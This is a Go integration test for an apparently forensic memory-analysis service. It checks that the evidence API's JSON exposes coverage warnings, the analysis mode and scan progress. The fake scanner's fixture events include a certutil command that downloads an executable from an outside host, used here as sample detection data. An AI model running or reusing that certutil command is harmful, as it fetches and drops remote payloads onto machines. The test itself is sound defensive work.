package api

import (
	"encoding/json"
	"net/http"
	"testing"
	"time"

	"tracefall/internal/memory"
	"tracefall/internal/model"
)

// The collection card in the dashboard is rendered from GET
// /api/cases/{id}/evidence. A memory collection used to show only file and
// event counts, so a truncated image and a native-only analysis read exactly
// like a complete one. These fields are the contract the card reads:
//
//	coverage_warning   the sentence the API already records in memory.json
//	analysis_mode      what actually ran (native_only, volatility, both)
//	analysis_reason    why, when it was not plain Volatility
//	memory             coverage summary and the live scan's byte progress
//
// This test asserts the JSON, not the Go struct: the UI reads JSON.
func TestMemoryIntegration_CollectionCardExposesTheMemoryAnalysis(t *testing.T) {
	waitForMemoryScanGrace(t, 60*time.Second)
	svc := newTestService(t)
	sc := &fakeNativeScanner{name: "memscan@test", events: []model.Event{
		{EventType: memory.EventMemoryStringIndicator, Extra: map[string]string{"physical_offset": "4096", "kind": "url", "indicator": "http://a.lhr.life/x"}},
		{EventType: memory.EventMemoryCommandFragment, CommandLine: `cmd.exe /c certutil -urlcache -f http://a.lhr.life/x a.exe`},
	}}
	svc.SetNativeScanner(sc)
	t.Cleanup(func() { svc.SetNativeScanner(nil) })

	c, err := svc.CreateCase("card", "")
	if err != nil {
		t.Fatal(err)
	}
	// 60 MiB with 4 MiB of data: >90% zero, so the coverage pass warns and
	// memory-image-incomplete has something to report.
	const size = int64(60) << 20
	img := sparseMemoryImage(t, size, [2]int64{0, 4 << 20})
	res, err := svc.DiscoverEvidenceFromPath(c.ID, img)
	if err != nil {
		t.Fatal(err)
	}
	ids, _ := svc.EvidenceFileIDs(c.ID, res.Collection.ID, EvidenceFilter{})
	if _, err := svc.ImportEvidence(c.ID, res.Collection.ID, ids); err != nil {
		t.Fatal(err)
	}

	mux := routerFor(svc)
	rec := rawGet(t, mux, "/api/cases/"+c.ID+"/evidence")
	if rec.Code != http.StatusOK {
		t.Fatalf("evidence list: %d %s", rec.Code, rec.Body.String())
	}
	var cards []map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &cards); err != nil {
		t.Fatalf("evidence list is not a JSON array: %v", err)
	}
	if len(cards) != 1 {
		t.Fatalf("cards = %d", len(cards))
	}
	card := cards[0]
	if s, _ := card["coverage_warning"].(string); s == "" {
		t.Error("the card carries no coverage_warning, so a truncated image looks like a complete one")
	}
	if got := card["analysis_mode"]; got != memoryModeNativeOnly {
		t.Errorf("analysis_mode = %v, want %q", got, memoryModeNativeOnly)
	}
	if s, _ := card["analysis_reason"].(string); s == "" {
		t.Error("analysis_mode is native_only but the card states no reason")
	}
	mem, ok := card["memory"].(map[string]any)
	if !ok {
		t.Fatalf("the card has no memory object: %v", card)
	}
	for key, want := range map[string]float64{
		"size_bytes": float64(size),
		"data_bytes": float64(4 << 20),
		// The four contiguous 1 MiB blocks hold data, and adjacent
		// blocks are merged, so the map has ONE extent.
		"extent_count": 1,
		"bytes_read":   float64(size),
		"bytes_total":  float64(size),
	} {
		if got, _ := mem[key].(float64); got != want {
			t.Errorf("memory.%s = %v, want %v", key, mem[key], want)
		}
	}
	if got := mem["scan_status"]; got != "complete" {
		t.Errorf("memory.scan_status = %v, want complete", got)
	}
	if got, _ := mem["native_events"].(float64); got <= 0 {
		t.Errorf("memory.native_events = %v: the native pass ran but the card does not say it found anything", mem["native_events"])
	}
	if got := mem["native_scanner"]; got != "memscan@test" {
		t.Errorf("memory.native_scanner = %v", got)
	}
}
